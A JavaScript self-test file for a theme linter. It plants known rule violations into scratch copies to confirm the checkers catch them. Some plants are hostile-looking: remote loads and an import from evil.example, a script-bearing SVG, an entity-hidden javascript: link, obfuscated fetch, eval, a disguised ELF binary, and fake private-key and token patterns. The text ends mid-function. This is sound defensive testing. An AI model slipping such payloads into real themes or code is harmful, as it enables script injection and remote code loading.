// The tests test themselves (the designer, 2026-12-10: "you need to actually create the fail of it so that tests are
// for sure set up correctly ... find the error and start refining the tests around that error until it's reliable").
// A scratch copy of the theme (and of the builder) gets one known mistake at a time, and the suite that owns that
// rule must catch it. Then the other way: correct changes are planted, and NO suite may fail on them, so a test can
// never cry wolf. An untouched copy must pass. A test that can never fail proves nothing; one that fails on good work
// gets ignored.
import { chmodSync, copyFileSync, cpSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { loadTheme } from "../lib/theme.mjs";
import { finish as closeBrowser, stopServer } from "../lib/browser.mjs";
import { noMock, noPlugList } from "../lib/daegon_data.mjs";
export const name = "selftest";
export const slow = true;
export const once = true;   // the plants are written against daegon_terminal, the first theme

const QUICK = ["atoms", "values", "levels", "template", "manifest", "inline", "builder", "security"];   // must all pass on an untouched copy
const ALSO = ["contrast", "secrets", "behaviour", "visual"];   // judged by what a plant ADDS to the untouched copy's failures
const OTHER = ["outputs", "code", "repo", "build"];   // judged only on the cases a plant names (its fifth item), so what the copy already fails never counts
const NEEDS_OUTPUT = new Set(["behaviour", "visual", "outputs", "build"]);   // these read build/*/output/ of the scratch copy
const CASE_OPTS = { build: { full: false } };   // build: only the compile and the current-check, not the whole pipeline
const BROWSER = new Set(["behaviour", "visual"]);   // these need a scratch copy the test browser can serve
const NAMED = new Set([...BROWSER, ...OTHER]);   // judged only on the plant's named cases
const T = (f) => ["theme", f], B = (f) => ["repo", `build/builder/${f}`];
const DO = (fn) => ["do", fn];   // a plant that is not a text edit (a link, a binary header, a mode): fn(themeDir)

// [what, where, change, the suite that must catch it]
const MUST_CATCH = [
  // inline styles, everywhere they can hide
  ["an inline style in the layout", T("templates/terminal/layout.html"), (s) => s.replace("<main ", '<main style="color: red" '), "inline"],
  ["a <style> block in the layout", T("templates/terminal/layout.html"), (s) => s.replace("</div>\n", "<style>.x{}</style></div>\n"), "inline"],
  ["a style set from component code", T("organisms/Button.ts"), (s) => s + "\nexport const x = (e: HTMLElement) => { e.style.color = 'red'; };\n", "inline"],
  ["a style set with setAttribute in the builder", B("draw.js"), (s) => s + '\nexport const y = (e) => e.setAttribute("style", "color: red");\n', "inline"],
  ["cssText in the builder", B("navigate.js"), (s) => s + "\nexport const z = (e) => { e.style.cssText = 'color: red'; };\n", "inline"],
  ["a stray stylesheet in the theme", T("extra.css"), () => ".x { color: var(--color-text); }\n", "inline"],
  // values come from the atoms
  ["a raw colour in a molecule", T("molecules/Mark.css"), (s) => s.replace("var(--color-text-dim)", "#ff0000"), "values"],
  ["an rgb() colour in an organism", T("organisms/Done.css"), (s) => s.replace("var(--color-text)", "rgb(1, 2, 3)"), "values"],
  ["a raw size in an organism", T("organisms/Menu.css"), (s) => s.replace("margin: 0;", "margin: 12px;"), "values"],
  ["a raw time in a transition", T("organisms/MenuRow.css"), (s) => s.replace("var(--duration-fast)", "150ms"), "values"],
  ["a raw size in the template", T("templates/terminal/layout.css"), (s) => s.replace("var(--size-detail) var(--size-column)", "300px var(--size-column)"), "values"],
  ["a token defined in a molecule", T("molecules/Key.css"), (s) => s + "\n:root { --color-extra: var(--color-text); }\n", "values"],
  ["an unknown token", T("molecules/Rule.css"), (s) => s.replace("var(--color-line)", "var(--color-nowhere)"), "values"],
  // atoms are atoms
  ["a value in atoms/main.css", T("atoms/main.css"), (s) => s + "\n:root { --color-x: #000; }\n", "atoms"],
  ["a shipped font without its license", DO((d) => rmSync(join(d, "atoms", "fonts", "DepartureMono-OFL.md"))), null, "atoms"],
  ["a font file nothing loads", DO((d) => copyFileSync(join(d, "atoms", "fonts", "DepartureMono-Regular.woff2"), join(d, "atoms", "fonts", "Spare-Regular.woff2"))), null, "atoms"],
  ["a stray file among the fonts", DO((d) => writeFileSync(join(d, "atoms", "fonts", "notes.md"), "x\n")), null, "atoms"],
  ["a font loaded from the internet", T("atoms/typography.css"), (s) => s.replace('url("fonts/DepartureMono-Regular.woff2")', 'url("https://example.com/x.woff2")'), "security"],
  ["a class styled in an atom file", T("atoms/colors.css"), (s) => s + "\n.x { color: var(--color-text); }\n", "atoms"],
  ["a token in the wrong atom file", T("atoms/sizes.css"), (s) => s.replace("--size-control:", "--color-control:"), "atoms"],
  ["a token defined twice", T("atoms/spacing.css"), (s) => s.replace("--space-xs: 4px;", "--space-xs: 4px;\n  --space-xs: 5px;"), "atoms"],
  ["an atom file not imported", T("atoms/main.css"), (s) => s.replace('@import url("easings.css");\n', ""), "atoms"],
  ["an unknown kind of atom file", T("atoms/shadows.css"), () => ":root { --shadow-x: none; }\n", "atoms"],
  ["a time inside a movement type", T("atoms/animations.css"), (s) => s.replace("from { opacity: 0; } to { opacity: 1; }", "from { opacity: 0; transition: opacity 1s; } to { opacity: 1; }"), "atoms"],
  ["a token pointing at a missing token", T("atoms/spacing.css"), (s) => s.replace("var(--space-lg)", "var(--space-huge)"), "atoms"],
  // molecules are molecules, organisms are organisms
  ["a molecule styling an organism's class", T("molecules/Locked.css"), (s) => s + "\n.row { color: var(--color-text); }\n", "levels"],
  ["a molecule built from another molecule", T("theme.yaml"), (s) => s.replace("  Rule:\n    style: molecules/Rule.css\n", "  Rule:\n    style: molecules/Rule.css\n    uses: [Mark]\n"), "levels"],
  ["an organism built from nothing", T("theme.yaml"), (s) => s.replace("    uses: [Mark]\n", "", 1), "levels"],
  ["an organism touching what it is not built from", T("organisms/Head.css"), (s) => s + "\n.head .row-meta { color: var(--color-text); }\n", "levels"],
  ["two components owning one class", T("molecules/Key.css"), (s) => s + "\n.hint { color: var(--color-text); }\n", "levels"],
  ["a rule repeated in three components", T("organisms/Done.css"), (s) => s + "\n.done .mark { color: var(--color-text); }\n.status .mark { color: var(--color-text); }\n", "levels"],
  ["a component used that does not exist", T("theme.yaml"), (s) => s.replace("uses: [MenuRow]", "uses: [MenuRow, Ghost]"), "levels"],
  ["a component built from itself", T("theme.yaml"), (s) => s.replace("uses: [MenuRow]", "uses: [MenuRow, Menu]"), "levels"],
  ["a molecule's file in organisms/", T("theme.yaml"), (s) => s.replace("style: molecules/Rule.css", "style: organisms/Rule.css"), "levels"],
  // templates only place
  ["the template changing a component's look", T("templates/terminal/layout.css"), (s) => s + "\n.frame-side .facts { color: var(--color-text); }\n", "template"],
  ["the template rearranging a component's insides", T("templates/terminal/layout.css"), (s) => s + "\n.frame-side .facts { grid-template-columns: 1fr; }\n", "template"],
  ["an opening slots.yaml does not declare", T("templates/terminal/layout.html"), (s) => s.replace('data-slot="reply"', 'data-slot="reply2"'), "template"],
  ["a required slot missing from the layout", T("templates/terminal/layout.html"), (s) => s.replace(' data-slot="path"', ""), "template"],
  ["a handler in the layout", T("templates/terminal/layout.html"), (s) => s.replace("<main ", '<main onclick="x()" '), "template"],
  // the manifest agrees with the files
  ["a component file nothing lists", T("molecules/Stray.css"), () => ".stray { color: var(--color-text); }\n", "manifest"],
  ["provides pointing at nothing", T("theme.yaml"), (s) => s.replace("view.done: organisms/Done", "view.done: organisms/Nowhere"), "manifest"],
  ["provides naming a piece that is not required", T("theme.yaml"), (s) => s.replace("view.done: organisms/Done", "view.done: organisms/Done\n  view.made_up: organisms/Done"), "manifest"],
  ["the sheet not loading a component", T("mockup/pieces/index.html"), (s) => s.replace('<link rel="stylesheet" href="../../organisms/Fact.css">\n', ""), "manifest"],
  ["a theme file pointing outside the theme", T("templates/terminal/layout.css"), (s) => s + '\n@import url("../../../outside.css");\n', "manifest"],
  ["the theme's name not matching its folder", T("theme.yaml"), (s) => s.replace("name: daegon_terminal", "name: daegon_other"), "manifest"],
  // the builder draws only with the theme's components
  ["the builder drawing a class no component styles", B("draw.js"), (s) => s.replace('el("p", "says", node.says)', 'el("p", "unstyled-thing", node.says)'), "builder"],
  ["a slot the builder fills missing from the template", T("templates/terminal/slots.yaml"), (s) => s.replace("  - id: reply\n", "  - id: reply_gone\n"), "builder"],
  // contrast and access: WCAG AA (the designer, 2026-12-10: "use the gold standard for best practices")
  ["muted text too dark to read", T("atoms/colors.css"), (s) => s.replace(/--color-text-muted:\s*#[0-9a-f]+/i, "--color-text-muted: #3a3a38"), "contrast"],
  ["the filled button's text too light", T("atoms/colors.css"), (s) => s.replace(/--color-on-fill:\s*#[0-9a-f]+/i, "--color-on-fill: #cfcfcb"), "contrast"],
  ["a state shown by colour alone (its mark removed)", T("theme.yaml"), (s) => s.replace(/\n    waiting: '[^']*'/, ""), "contrast"],
  ["the danger mark removed", T("theme.yaml"), (s) => s.replace(/\n  danger: '! '/, ""), "contrast"],
  ["reduced motion not honoured", T("atoms/durations.css"), (s) => s.replace(/@media \(prefers-reduced-motion[\s\S]*$/, ""), "contrast"],
  ["a colour token that resolves to nothing", T("atoms/colors.css"), (s) => s.replace(/--color-text-muted:\s*#[0-9a-f]+/i, "--color-text-muted: var(--color-nowhere)"), "contrast"],
  // security: a theme from a stranger can reach nothing outside itself
  ["an image loaded from the internet", T("molecules/Mark.css"), (s) => s + '\n.x { background: url("https://evil.example/a.png"); }\n', "security"],
  ["an address hidden by a CSS escape", T("molecules/Mark.css"), (s) => s + "\n.x { background: url(\\68 ttps://evil.example/a.png); }\n", "security"],
  ["a font from the internet", T("molecules/Text.css"), (s) => s + '\n@font-face { font-family: "X"; src: url("https://fonts.example/x.woff2") format("woff2"); }\n', "security"],
  ["an svg with a script", T("mockup/icon.svg"), () => '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><script>alert(1)</script><rect/></svg>\n', "security"],
  ["an iframe in the layout", T("templates/terminal/layout.html"), (s) => s.replace(/<\/div>\s*$/, '<iframe src="x.html"></iframe></div>\n'), "security"],
  ["a javascript: link hidden by entities", T("templates/terminal/layout.html"), (s) => s.replace(/<\/div>\s*$/, '<a href="jav&#x61;&#9;script:alert(1)">x</a></div>\n'), "security"],
  ["a component calling the network", T("organisms/Button.ts"), (s) => s + '\nfetch("/x");\n', "security"],
  ["fetch hidden behind window[...]", T("organisms/Button.ts"), (s) => s + '\nwindow["fe" + "tch"]("/x");\n', "security"],
  ["eval in a component", T("organisms/Button.ts"), (s) => s + '\neval("1+1");\n', "security"],
  ["a component writing to storage", T("organisms/Button.ts"), (s) => s + '\nlocalStorage.setItem("a", "b");\n', "security"],
  ["innerHTML in a component", T("organisms/Button.ts"), (s) => s + '\ndocument.body.innerHTML = "<b>x</b>";\n', "security"],
  ["an import from the internet", T("organisms/Button.ts"), (s) => s + '\nimport x from "https://evil.example/x.js";\n', "security"],
  ["a hidden right-to-left character in code", T("organisms/Button.ts"), (s) => s + "\nconst a = 1; // ‮ }\n", "security"],
  ["a long base64 blob in code", T("organisms/Button.ts"), (s) => s + `\nconst b = "${"QWxhZGRpbjpvcGVuIHNlc2FtZS9+Kz0".repeat(10)}";\n`, "security"],
  ["a program hidden as a picture", T("atoms/x.png"), () => "\x7fELF\x02\x01\x01\x00rest", "security"],
  ["a shell script in the theme", T("atoms/run.sh"), () => "#!/bin/sh\necho hi\n", "security"],
  ["a hidden file", T(".env"), () => "KEY=x\n", "security"],
  ["a link to a file outside the theme", DO((d) => symlinkSync("/etc/hostname", join(d, "molecules", "link.css"))), null, "security"],
  ["an unknown key in theme.yaml", T("theme.yaml"), (s) => s + "\nhooks:\n  postinstall: x\n", "security"],
  ["a YAML tag in theme.yaml", T("theme.yaml"), (s) => s.replace(/^title: .*$/m, "title: !!js/function 'x'"), "security"],
  ["a README linking to a site over plain http", T("README.md"), (s) => s + "\nSee [docs](http://example.org/docs).\n", "security"],
  ["a README link whose text shows another site", T("README.md"), (s) => s + "\n[https://github.com/x/y](https://evil.example/y)\n", "security"],
  // key material never left where it could leak
  ["a private key left in a build output", ["repo", "build/check/output/leak.txt"], () => "-----BEGIN OPENSSH " + "PRIVATE KEY-----\nnot-a-real-key\n", "secrets"],
  ["an SSH signature saved by the builder", ["repo", "build/blueprint/output/signed.txt"], () => "-----BEGIN SSH " + "SIGNATURE-----\nU1NIU0lH\n", "secrets"],
  // behaviour in a real browser: the navigator broken one rule at a time
  ["two backs no longer going to the start", B("navigate.js"), (s) => s.replace("const DOUBLE_BACK_MS = 400;", "const DOUBLE_BACK_MS = 0;"), "behaviour", "back twice quickly"],
  ["a dangerous button running on its first press", B("navigate.js"), (s) => s.replace('theme.danger.confirm === "second_press"', "false"), "behaviour", "needs a second press"],
  ["coming back up landing on the first line", B("navigate.js"), (s) => s.replace("sel = cursor[i] !== undefined ? cursor[i] : Math.max(0, found);", "sel = 0;"), "behaviour", "lands on the line"],
  ["moving onto a field starting typing", B("navigate.js"), (s) => s.replace("if (editing) startTyping();", "startTyping();"), "behaviour", "only highlights it"],
  ["the entering motion on every move", B("navigate.js"), (s) => s.replace("else return;\n    e.preventDefault(); draw();", "else return;\n    entering = true; e.preventDefault(); draw();"), "behaviour", "entering motion"],
  ["the detail panel stuck on the first row", B("navigate.js"), (s) => s.replace("sel < rows().length ? rows()[sel] : null", "sel < rows().length ? rows()[0] : null"), "behaviour", "detail panel"],
  ["required fields not checked", B("navigate.js"), (s) => s.replace("if (empty.length) {", "if (false) {"), "behaviour", "required fields"],
  ["a pick not filling its field", B("navigate.js"), (s) => s.replace("} else values[id] = v;", "} else { /* nothing */ }"), "behaviour", "pick field"],
  // live data and commands (the audit of 2026-12-10): each fix undone, one at a time
  ["a fixed screen not reading what it shows", B("navigate.js"), (s) => s.replace("} else if (node.readAt && node.value === undefined) {", "} else if (false) {"), "behaviour", "shows what it read"],
  ["a list whose items open nothing left empty", B("navigate.js"), (s) => s.replace("(node.itemTemplate || node.itemsOnly)", "node.itemTemplate"), "behaviour", "open nothing shows its rows"],
  ["a typed name not reaching the command's address", B("navigate.js"), (s) => s.replace("fillPathBy(pick.at, body, picked())", "fillPathBy(pick.at, {}, picked())"), "behaviour", "fills its part of the command's address"],
  ["a workflow run with no address", B("from_blueprint.js"), (s) => s.replace('if (!run.at && String(p.source || "").startsWith("workflow:") && testAt)', "if (false)"), "behaviour", "through the gateway's test command"],
  ["a command's answer thrown away", B("navigate.js"), (s) => s.replace("if (lastResult) { drawDetail(", "if (false) { drawDetail("), "behaviour", "gives back shows"],
  ["a second pick replacing the first", B("navigate.js"), (s) => s.replace("if (pick.several && v) {", "if (false) {"), "behaviour", "picking two names"],
  ["reduced motion ignored in the browser", T("atoms/durations.css"), (s) => s.replace(/@media \(prefers-reduced-motion[\s\S]*$/, ""), "behaviour", "reduced motion"],
  ["the builder's test panel running off the screen", B("missing.css"), (s) => s.replace("max-height: calc(100vh - 24px); overflow-y: auto; overflow-wrap: anywhere; box-sizing: border-box;\n}", "}"), "behaviour", "stay inside the window"],
  // the look, pixel by pixel
  ["a spacing token changed by 2px", T("atoms/spacing.css"), (s) => s.replace("--space-sm: 8px;", "--space-sm: 10px;"), "visual", "'start'"],
  ["the center column 20px narrower", T("atoms/sizes.css"), (s) => s.replace("--size-column: 680px;", "--size-column: 660px;"), "visual", "'list'"],
  // audit of 2026-12-10: rules that had no plant, or let a way of writing the mistake through
  ["a negative size written raw", T("organisms/Menu.css"), (s) => s.replace("margin: 0;", "margin: -8px;"), "values"],
  ["a negative size inside translateX()", T("organisms/Menu.css"), (s) => s + "\n.menu { transform: translateX(-10px); }\n", "values"],
  ["a size with an upper-case unit", T("organisms/Menu.css"), (s) => s.replace("margin: 0;", "margin: 14PX;"), "values"],
  ["a named colour (red)", T("organisms/Menu.css"), (s) => s + "\n.menu { color: red; }\n", "values"],
  ["a named colour (black) in a border", T("organisms/Menu.css"), (s) => s + "\n.menu { border: var(--size-outline) solid black; }\n", "values"],
  ["a named colour (white) written in capitals", T("organisms/Menu.css"), (s) => s + "\n.menu { background: WHITE; }\n", "values"],
  ["a named colour (rebeccapurple)", T("organisms/Menu.css"), (s) => s + "\n.menu { outline-color: rebeccapurple; }\n", "values"],
  ["theme.yaml without its title", T("theme.yaml"), (s) => s.replace(/^title: .*\n/m, ""), "manifest", "has 'title'"],
  ["theme.yaml without its marks", T("theme.yaml"), (s) => s.replace(/^marks:\n(?:  .*\n|\n)+/m, ""), "manifest", "has 'marks'"],
  ["a theme format the builder does not read", T("theme.yaml"), (s) => s.replace("format: 2", "format: 9"), "manifest", "format is one the builder reads"],
  ["a component file that does not exist", T("theme.yaml"), (s) => s.replace("style: molecules/Rule.css", "style: molecules/RuleGone.css"), "manifest", "exists"],
  ["a component's built JavaScript missing", DO((d) => rmSync(join(d, "generated", "organisms", "Button.js"))), null, "manifest", "TypeScript is built"],
  ["the list of required pieces unreadable", ["repo", "build/check/required_components.yaml"], () => "{ not: [valid\n", "manifest", "required list"],
  ["a class drawn by navigate.js that no component styles", B("navigate.js"), (s) => s + '\nexport const q = () => el("p", "unstyled-nav", "x");\n', "builder"],
  ["a class set on the builder page that no component styles", B("index.html"), (s) => s.replace("</body>", '<div class="ghost-panel"></div>\n</body>'), "builder"],
  ["a class added with classList by live.js that no component styles", B("live.js"), (s) => s + '\nexport const w = (e) => e.classList.add("ghost-state");\n', "builder"],
  ["a style written on the builder's page", B("index.html"), (s) => s.replace("</body>", '<p style="color: red">x</p>\n</body>'), "inline"],
  ["a style set from live.js", B("live.js"), (s) => s + "\nexport const v = (e) => { e.style.color = 'red'; };\n", "inline"],
  ["a builder file gone", DO((d) => rmSync(join(d, "..", "build", "builder", "from_blueprint.js"))), null, "inline", "from_blueprint.js"],
  ["a builder file gone (builder suite)", DO((d) => rmSync(join(d, "..", "build", "builder", "draw.js"))), null, "builder", "draw.js"],
  // key material: every pattern, planted in a build output (each text is built from two halves, so this file never holds one whole)
  ["a private key (RSA)", ["repo", "build/check/output/leak.txt"], () => "-----BEGIN RSA " + "PRIVATE KEY-----\nnot-a-real-key\n", "secrets"],
  ["an SSH certificate", ["repo", "build/check/output/leak.txt"], () => "ssh-ed25519-cert-v01@" + "openssh.com AAAA" + "C".repeat(50) + "\n", "secrets"],
  ["an SSH public key blob", ["repo", "build/check/output/leak.txt"], () => "ssh-ed25519 " + "AAAA" + "D".repeat(70) + "\n", "secrets"],
  ["a DAEGON session value", ["repo", "build/check/output/leak.txt"], () => "X-Daegon-" + "Session: " + "abcdef0123456789abcdef0123\n", "secrets"],
  ["a session token in JSON", ["repo", "build/check/output/leak.txt"], () => '{"to' + 'ken": "' + "e".repeat(30) + '"}\n', "secrets"],
  ["a GitHub token", ["repo", "build/check/output/leak.txt"], () => "gh" + "p_" + "A1b2".repeat(9) + "\n", "secrets"],
  // security: ways the audit found unplanted
  ["a theme file marked executable", DO((d) => chmodSync(join(d, "molecules", "Mark.css"), 0o755)), null, "security", "plain, allowed, honest"],
  ["a zero-width character in a stylesheet", T("molecules/Mark.css"), (s) => s + "\n/* a\u200bb */\n", "security", "no hidden characters"],
  ["a meta refresh in the layout", T("templates/terminal/layout.html"), (s) => s.replace("<main ", '<meta http-equiv="refresh" content="0;url=x.html"><main '), "security", "no frame, plug-in"],
  ["a srcdoc in the layout", T("templates/terminal/layout.html"), (s) => s.replace("<main ", '<main srcdoc="<b>x</b>" '), "security", "no frame, plug-in"],
  ["an svg with a foreignObject", T("mockup/icon.svg"), () => '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><foreignObject width="5" height="5"/></svg>\n', "security", "safe image"],
  ["a CSS expression()", T("molecules/Mark.css"), (s) => s + "\n.x { width: expression(1); }\n", "security", "no outside address"],
  ["a stylesheet too big to scan", T("molecules/Mark.css"), (s) => s + "\n/* padding */\n".repeat(80000), "security", "no hidden characters"],
  ["a NUL byte hidden in a stylesheet", T("molecules/Mark.css"), (s) => s + "\n/* a\u0000b */\n", "security", "no hidden characters"],
  // contrast: the parts and marks
  ["a button border too dark to see", T("organisms/Button.css"), (s) => s.replace("solid var(--color-text-muted)", "solid var(--color-ground)"), "contrast", "reaches 3:1"],
  ["two states shown by the same glyph", T("theme.yaml"), (s) => s.replace("waiting: '○ '", "waiting: '● '"), "contrast", "differ from each other"],
  // template, atoms, levels
  ["a template without its layout.css", DO((d) => rmSync(join(d, "templates", "terminal", "layout.css"))), null, "template", "has layout.html, layout.css and slots.yaml"],
  ["a <script> in the layout", T("templates/terminal/layout.html"), (s) => s.replace(/<\/div>\s*$/, "<script>1</script></div>\n"), "template", "no script, style or handler"],
  ["atoms/main.css importing a file that is not there", T("atoms/main.css"), (s) => s.replace('@import url("easings.css");\n', '@import url("easings.css");\n@import url("ghost.css");\n'), "atoms", "which exists"],
  ["a component whose files are gone", T("theme.yaml"), (s) => s.replace("style: molecules/Rule.css", "style: molecules/RuleGone.css"), "levels", "files exist"],
  // the repo-wide and build suites
  ["a stale generated JavaScript (the .ts changed, not rebuilt)", T("organisms/Button.ts"), (s) => s + "\nexport const planted = 1;\n", "build", ["TypeScript builds", "generated JavaScript was current"]],
  ["a duplicate plug id in the plug list", ["repo", "build/survey/output/daegon_plugs.yaml"], (s) => { const ids = [...s.matchAll(/^- id: .*$/gm)]; return s.replace(ids[1][0], ids[0][0]); }, "outputs", "is whole"],
  ["a script that does not parse", ["repo", "build/check/zz_broken.mjs"], () => "export const = ;\n", "code", "zz_broken.mjs parses"],
  ["a script that can fail and names no error code", ["repo", "build/check/zz_nocodes.mjs"], () => "// does a thing\nprocess.exit(1);\n", "code", "zz_nocodes.mjs names"],
  ["a stray file at the top of the repo", ["repo", "stray_notes.txt"], () => "x\n", "repo", "stray_notes.txt"],
];
// correct work that no suite may fail on
const MUST_PASS = [
  ["a new token used by a component", [[T("atoms/colors.css"), (s) => s.replace("--color-line:", "--color-accent: #ffffff;\n  --color-line:")], [T("molecules/Mark.css"), (s) => s.replace("var(--color-text-dim)", "var(--color-accent)")]]],
  ["zero and 100% written plainly", [[T("organisms/Actions.css"), (s) => s.replace("flex-wrap: wrap;", "flex-wrap: wrap; padding: 0; width: 100%;")]]],
  ["a comment that mentions style=", [[T("templates/terminal/layout.html"), (s) => s.replace("<div ", '<!-- never write style="..." here -->\n<div ')]]],
  ["an organism arranging what it is built from", [[T("organisms/Actions.css"), (s) => s + "\n.actions .btn { margin: 0; }\n"]]],
  ["a component reacting to a shared state", [[T("molecules/Mark.css"), (s) => s + "\n.is-selected .mark { color: var(--color-text); }\n"]]],
  ["the template placing a component", [[T("templates/terminal/layout.css"), (s) => s + "\n.frame-side .facts { margin-top: var(--space-sm); }\n"]]],
  ["a component given a variant class it owns", [[T("organisms/Facts.css"), (s) => s + "\n.facts-wide { gap: 0 var(--space-xxl); }\n"]]],
  ["a local font", [[T("molecules/Text.css"), (s) => s + '\n@font-face { font-family: "X"; src: url("fonts/x.woff2") format("woff2"); }\n'], [T("fonts/x.woff2"), () => "wOF2\x00\x01\x00\x00"]]],
  ["a README link over https", [[T("README.md"), (s) => s + "\nSee [the docs](https://example.org/docs/themes).\n"]]],
  ["scroll-behavior in a component", [[T("organisms/Menu.css"), (s) => s + "\n.menu { scroll-behavior: smooth; overscroll-behavior: contain; }\n"]]],
  ["a code comment naming fetch", [[T("organisms/Button.ts"), (s) => s + "\n// never call fetch( or eval( here; a theme draws only\n"]]],
  ["a clean svg icon in the mockup", [[T("mockup/icon.svg"), () => '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><defs><path id="a" d="M0 0h5v5z"/></defs><use href="#a"/></svg>\n']]],
  ["colour words that carry no colour, a negative made from tokens, a quoted font name", [[T("organisms/Menu.css"), (s) => s + '\n.menu { background: transparent; border-color: currentColor; outline-color: inherit; margin-left: calc(-1 * var(--space-sm)); font-family: "Tan Pearl", monospace; animation-name: tan; }\n']]],
  ["a class a component owns, drawn from navigate.js and live.js", [[B("navigate.js"), (s) => s + '\nexport const q2 = () => el("p", "says", "x");\nexport const q3 = (e) => e.classList.toggle("is-selected");\n'], [B("live.js"), (s) => s + '\nexport const w2 = (e) => e.querySelector(".row .caret");\n']]],
  ["a .ts change that is rebuilt", [[T("organisms/Button.ts"), (s) => s + "\nexport const planted = 1;\n"], [DO((d) => spawnSync("node", ["build/components/build_components.mjs", d], { cwd: join(d, ".."), encoding: "utf8" })), null]], ["build"]],
  ["a script that names its codes in its header", [[["repo", "build/check/zz_codes.mjs"], () => "// Errors: ZZ_E1 bad input\nprocess.exit(1);\n"]], ["code"]],
  ["text made easier to read", [[T("atoms/colors.css"), (s) => s.replace(/--color-text-muted:\s*#[0-9a-f]+/i, "--color-text-muted: #b0b0ab")]]],
];

export function cases(t) {
  // a scratch repo: build/ copied (with its outputs when the browser will draw from it), tools/ and tests/ linked, the
  // theme copied. The drive this runs on may report every file as executable; the copy is set to plain files first so
  // a planted executable stands out.
  const fresh = (output = false) => {
    const dir = mkdtempSync(join(tmpdir(), "theme-selftest-"));
    for (const d of ["tools", "tests", ...(output ? ["node_modules"] : [])]) symlinkSync(join(t.repo, d), join(dir, d));
    cpSync(join(t.repo, "build"), join(dir, "build"), { recursive: true, filter: (p) => output || !/\/output(\/|$)/.test(p) });
    cpSync(t.root, join(dir, t.name), { recursive: true });
    (function plain(d) { for (const n of readdirSync(d)) { const f = join(d, n), st = statSync(f); if (st.isDirectory()) plain(f); else chmodSync(f, 0o644); } })(join(dir, t.name));
    return dir;
  };
  const drop = async (dir) => { await stopServer(dir); rmSync(dir, { recursive: true, force: true }); };
  // the failing case ids and problems of these suites on a scratch repo (only the cases whose about holds `only`)
  const failures = async (dir, suites, only = null) => {
    const theme = loadTheme(dir, t.name), out = [];
    for (const s of suites) for (const c of await SUITES.get(s).cases(theme, { full: true, ...CASE_OPTS[s] })) {
      if (c.warn || c.skip) continue;
      // `only` names the cases a plant must break: the cases whose about holds it (a list: any of them), so the other
      // cases of a slow or repo-wide suite are not run at all
      if (only && !(Array.isArray(only) ? only : [only]).some((o) => c.about.includes(o))) continue;
      const f = await c.check();
      if (f) out.push({ ...f, id: c.id, suite: s });
    }
    return out;
  };
  // what an untouched copy already fails (contrast fails the real theme until its colours are fixed), worked out once
  let base = null;
  const baseline = async () => {
    if (!base) { const dir = fresh(); try { base = new Set((await failures(dir, [...QUICK, "contrast"])).map((f) => f.id)); } finally { await drop(dir); } }
    return base;
  };
  const plant = (dir, [kind, file], change) => {
    if (kind === "do") { file(join(dir, t.name)); return true; }
    const p = kind === "theme" ? join(dir, t.name, file) : join(dir, file);
    let before = ""; try { before = readFileSync(p, "utf8"); } catch { /* a new file */ }
    const after = change(before);
    if (after === before) return false;
    mkdirSync(dirname(p), { recursive: true }); writeFileSync(p, after); return true;
  };
  const out = [];
  out.push({ id: "selftest.clean_copy_passes", about: `an untouched copy of ${t.name} passes every quick suite`, check: async () => {
    const dir = fresh();
    try { const f = await failures(dir, QUICK); return f.length ? { file: "tests/suites/selftest.mjs", line: 1, says: `an untouched copy fails ${f.length} cases (first: ${f[0].says})`, fix: "fix the theme, or the copy step" } : null; }
    finally { await drop(dir); }
  } });
  // a browser plant cannot be judged where its suite is skipped (no DAEGON, or CI for the approved looks)
  const browserWhy = (suite) => suite === "outputs" ? noPlugList() : BROWSER.has(suite) ? (noMock() || (suite === "visual" && process.env.CI ? "approved looks are made on the designer's machine" : null)) : null;
  for (const [what, where, change, suite, only] of MUST_CATCH) out.push({ id: `selftest.catches.${what}`, about: `the ${suite} suite catches ${what}${browserWhy(suite) ? ` (skipped: ${browserWhy(suite)})` : ""}`, skip: browserWhy(suite) || undefined, check: async () => {
    const known = NAMED.has(suite) ? new Set() : await baseline();
    const dir = fresh(NEEDS_OUTPUT.has(suite));
    try {
      if (!plant(dir, where, change)) return { file: `${where[1]}`, line: 1, says: `could not plant '${what}': the text it changes is gone`, fix: "update this plant in tests/suites/selftest.mjs to the current text" };
      return (await failures(dir, [suite], only)).some((f) => !known.has(f.id)) ? null : { file: `tests/suites/${suite}.mjs`, line: 1, says: `the ${suite} suite did NOT catch ${what}`, fix: "tighten that suite's rule until it catches it" };
    } finally { await drop(dir); }
  } });
  for (const [what, edits, extra = []] of MUST_PASS) out.push({ id: `selftest.allows.${what}`, about: `no suite fails on ${what}`, check: async () => {
    const known = await baseline();
    const dir = fresh(extra.some((x) => NEEDS_OUTPUT.has(x)));
    try {
      for (const [where, change] of edits) if (!plant(dir, where, change)) return { file: where[1], line: 1, says: `could not plant '${what}'`, fix: "update this plant in tests/suites/selftest.mjs" };
      const f = (await failures(dir, [...QUICK, "contrast", ...extra])).filter((x) => !known.has(x.id));
      return f.length ? { file: `tests/suites/${f[0].suite || "?"}.mjs`, line: 1, says: `a suite fails on correct work (${what}): ${f[0].says}`, fix: "loosen that rule: it must not fire on correct work" } : null;
    } finally { await drop(dir); }
  } });
  // the runner itself (tests/run.mjs), run as a child process on known input
  const runner = (args) => { const r = spawnSync("node", [join(t.repo, "tests/run.mjs"), ...args, "--json"], { cwd: t.repo, encoding: "utf8", timeout: 120000 }); let j = null; try { j = JSON.parse(r.stdout.trim().split("\n").pop()); } catch { /* not JSON */ } return { status: r.status, j }; };
  const bad = (says) => ({ file: "tests/run.mjs", line: 1, says, fix: "fix the runner (tests/run.mjs)" });
  out.push({ id: "selftest.runner.unknown_theme_fails", about: "run.mjs --theme with a name that is not a theme fails with TS_E1 and exits 1", check: () => {
    const { status, j } = runner(["--theme", "nope_not_a_theme", "--suite", "values"]);
    return status === 1 && j && j.failed >= 1 && j.problems.some((p) => p.code === "TS_E1") ? null : bad(`run.mjs --theme nope_not_a_theme exited ${status} with ${j ? JSON.stringify(j.problems.map((p) => p.code)) : "no JSON"}, wanted exit 1 and TS_E1`);
  } });
  out.push({ id: "selftest.runner.empty_suite_noticed", about: "run.mjs says so when a selected suite made no cases (a slow suite under --quick)", check: () => {
    const { j } = runner(["--quick", "--suite", "visual"]);
